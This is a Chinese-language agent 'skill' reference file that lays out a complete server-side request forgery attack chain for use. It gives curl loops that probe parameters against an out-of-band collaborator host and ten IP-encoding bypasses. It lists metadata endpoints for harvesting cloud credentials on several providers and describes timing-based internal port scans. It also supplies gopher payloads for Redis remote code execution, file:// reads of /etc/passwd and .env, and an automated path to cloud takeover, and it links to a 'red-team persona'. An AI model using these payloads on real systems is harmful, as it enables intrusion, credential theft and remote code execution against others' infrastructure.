---
skill: ssrf-server-side-request-forgery
name: ssrf-fullchain-skill
description: SSRF全攻击链 v1.0 — URL参数检测→IP绕过(10种编码+DNS Rebinding)+内网端口扫描+云元数据收割(AWS/GCP/Azure/阿里/华为/K8s)+gopher协议利用(Redis/MySQL/FastCGI RCE)+盲SSRF OOB验证
metadata:
  type: reference
  originSessionId: e9177636-c531-438a-b82e-578696ecd050
---

# ssrf-fullchain v1.0 — SSRF发现→内网→云元数据→RCE全链路

## 触发条件
URL参数含: `url= dest= path= redirect= callback= imageUrl= link= src= webhook= proxy= forward=` 等
Header含: `X-Forwarded-Host` `X-Real-IP` `Referer`
响应中服务端fetch了外部资源

## [1] SSRF参数自动发现 (15秒)

```bash
# 对目标所有参数追加SSRF探测URL
for param in url dest path redirect callback forward proxy webhook; do
  curl -k -x :8080 "https://example.com/api/fetch?${param}=http://BURP_COLLABORATOR"
done
```

## [2] IP绕过矩阵 (10种编码)

```bash
# <IP> = 云元数据IP
# 十进制: 2852039166 | 十六进制: 0xa9fea9fe | 八进制: 0251.0376.0251.0376

# 1. 十进制IP
http://2852039166/latest/meta-data/

# 2. 十六进制IP
http://0xa9fea9fe/latest/meta-data/

# 3. 八进制IP
http://0251.0376.0251.0376/latest/meta-data/

# 4. IPv6映射
http://[::ffff:<IP>]/latest/meta-data/

# 5. DNS Rebinding (example.com)
http://example.com/latest/meta-data/

# 6. URL解析混淆
http://localhost%23@<IP>/
http://example.com@<IP>/

# 7. 302重定向到内网
http://example.com/redirect → 302 → http://<IP>/

# 8. 短URL服务
http://example.com/xxxx → 302 → http://<IP>/

# 9. Unicode同形字
http://１６９.２５４.１６９.２５４/

# 10. 混合大小写+URL编码
hTtP://%31%36%39.%32%35%34.%31%36%39.%32%35%34/
```

## [3] 云元数据收割矩阵

```
AWS (<IP>):
  GET /latest/meta-data/ → 枚举所有路径
  GET /latest/meta-data/iam/security-credentials/<ROLE> → STS临时凭证
  GET /latest/user-data/ → 启动脚本中的密钥
  IMDSv2绕过: PUT /latest/api/token (X-aws-ec2-metadata-token-ttl-seconds:21600)

GCP (metadata.google.internal / <IP>):
  GET /computeMetadata/v1/instance/service-accounts/default/token
  Header: Metadata-Flavor: Google

Azure (<IP>):
  GET /metadata/identity/oauth2/token?api-version=2021-02-01&resource=https://example.com/
  Header: Metadata: true

阿里云 (<IP>):
  GET /latest/meta-data/ram/security-credentials/<ROLE>

华为云 (<IP>):
  GET /openstack/latest/meta_data.json

K8s:
  https://kubernetes.default.svc/api/v1/namespaces/default/pods
  Header: Authorization: Bearer <serviceaccount_token>
  file:///var/run/secrets/example.com/serviceaccount/token → 读token
```

## [4] 内网端口扫描 (通过SSRF timing)

```bash
# 对每个内网IP+端口发SSRF → 根据响应时间/错误判断端口开放
# 快速扫描常见内网服务端口
for port in 22 80 443 3306 6379 9200 27017 8080 8443 9090 2375 9000; do
  curl -k -x :8080 "https://example.com/fetch?url=http://<IP>:${port}/" -w "port=${port} time=%{time_total}\n"
done
# 响应快(连接成功) vs 超时(端口关闭) → 端口开放清单
```

## [5] 协议利用 (gopher/dict/file)

```
# gopher:// → 构造任意TCP数据包
# Redis RCE (写SSH key)
gopher://<IP>:6379/_*1%0d%0a$8%0d%0aflushall%0d%0a*3%0d%0a$3%0d%0aset%0d%0a$1%0d%0a1%0d%0a$64%0d%0a...
# Redis CRON RCE
gopher://<IP>:6379/_CONFIG%20SET%20dir%20/var/spool/cron/%0d%0a...

# dict:// → 服务指纹探测
dict://<IP>:6379/INFO → Redis信息
dict://<IP>:3306/ → MySQL版本

# file:// → 本地文件读取
file:///etc/passwd
file:///proc/self/environ
file:///app/.env
```

## [6] 盲SSRF OOB验证

```bash
# DNS通道 (最可靠)
curl "https://example.com/fetch?url=http://example.com"

# HTTP通道
curl "https://example.com/fetch?url=http://BURP_COLLABORATOR"

# 30秒轮询检查回调 → 收到=SSRF确认
```

## 自动攻击链

```
发现SSRF参数 → 
  [并行] 云元数据全厂商收割 + 内网常见端口Timing扫描
  → 如果拿到STS凭证 → 入凭据池 → 云资源接管
  → 如果发现Redis:6379 → gopher:// Redis RCE
  → 如果发现MySQL:3306 → gopher:// 认证绕过
  → 如果发现9000 → gopher:// FastCGI PHP-FPM RCE
  → 如果盲SSRF → OOB DNS+HTTP双通道验证
```

Related: [[red-team-persona]], [[chain-attack-templates]], [[cloud-metadata-ssrf-exploit]], [[lfi-file-inclusion-exploit-skill]]
